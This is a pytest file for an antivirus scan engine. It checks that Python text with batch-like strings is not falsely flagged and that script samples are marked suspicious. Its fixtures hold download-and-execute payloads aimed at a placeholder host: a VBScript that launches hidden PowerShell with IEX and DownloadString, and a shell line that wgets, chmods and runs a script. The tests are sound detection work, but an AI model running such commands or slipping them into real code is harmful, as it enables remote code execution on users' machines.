"""非 PE 脚本链不能把 .py/.jar 文本按 BAT 看门狗规则抬成可疑。"""

from __future__ import annotations

from dreamav.scan.engine import ScanEngine
from dreamav.scan.verdict import Verdict


def _engine() -> ScanEngine:
    return ScanEngine(
        use_tree=False, use_cnn=False, use_yara=False, use_hashes=False,
        use_packers=False, use_enzyme=False, use_vision=False,
    )


def test_python_watchdog_text_is_not_script_fp() -> None:
    payload = (
        b"# python file with bat-like strings\n"
        b"sc start MyService\n"
        b"tasklist | findstr /i my.exe\n"
        b"goto loop\n"
    )
    result = _engine().scan_bytes(payload, label="setup.py")
    assert result.verdict is Verdict.CLEAN
    assert not any("脚本检测链" in reason for reason in result.reasons)


def test_unknown_suffix_python_text_is_not_script_fp() -> None:
    payload = (
        b"# python file with bat-like strings\n"
        b"sc start MyService\n"
        b"tasklist | findstr /i my.exe\n"
        b"goto loop\n"
    )
    result = _engine().scan_bytes(payload, label="")
    assert result.verdict is Verdict.CLEAN
    assert not any("脚本检测链" in reason for reason in result.reasons)


def test_unknown_suffix_vbs_shell_run_is_suspicious() -> None:
    payload = (
        b'Set sh = CreateObject("WScript.Shell")\r\n'
        b'sh.Run "powershell -w hidden -nop -c IEX (New-Object Net.WebClient).'
        b'DownloadString(\'http://example.invalid/a.ps1\')", 0\r\n'
    )
    result = _engine().scan_bytes(payload, label="sample.gen-" + "a" * 64)
    assert result.verdict is Verdict.SUSPICIOUS
    assert result.script is not None
    assert "vbs_shell_run" in result.script.get("signals", [])


def test_python_suffix_still_skips_script_chain() -> None:
    payload = (
        b'Set sh = CreateObject("WScript.Shell")\r\n'
        b'sh.Run "powershell -w hidden -c calc.exe", 0\r\n'
    )
    result = _engine().scan_bytes(payload, label="sample.py")
    assert not any("脚本检测链" in reason for reason in result.reasons)


def test_shell_remote_download_and_chmod_is_suspicious() -> None:
    payload = (
        b"#!/bin/sh\n"
        b"cd /tmp; wget http://example.invalid/x.sh; chmod 777 x.sh; ./x.sh\n"
    )
    result = _engine().scan_bytes(payload, label="install.gen-" + "b" * 64)
    assert result.verdict is Verdict.SUSPICIOUS
    assert result.script is not None
    assert "shell_remote_pipe" in result.script.get("signals", [])

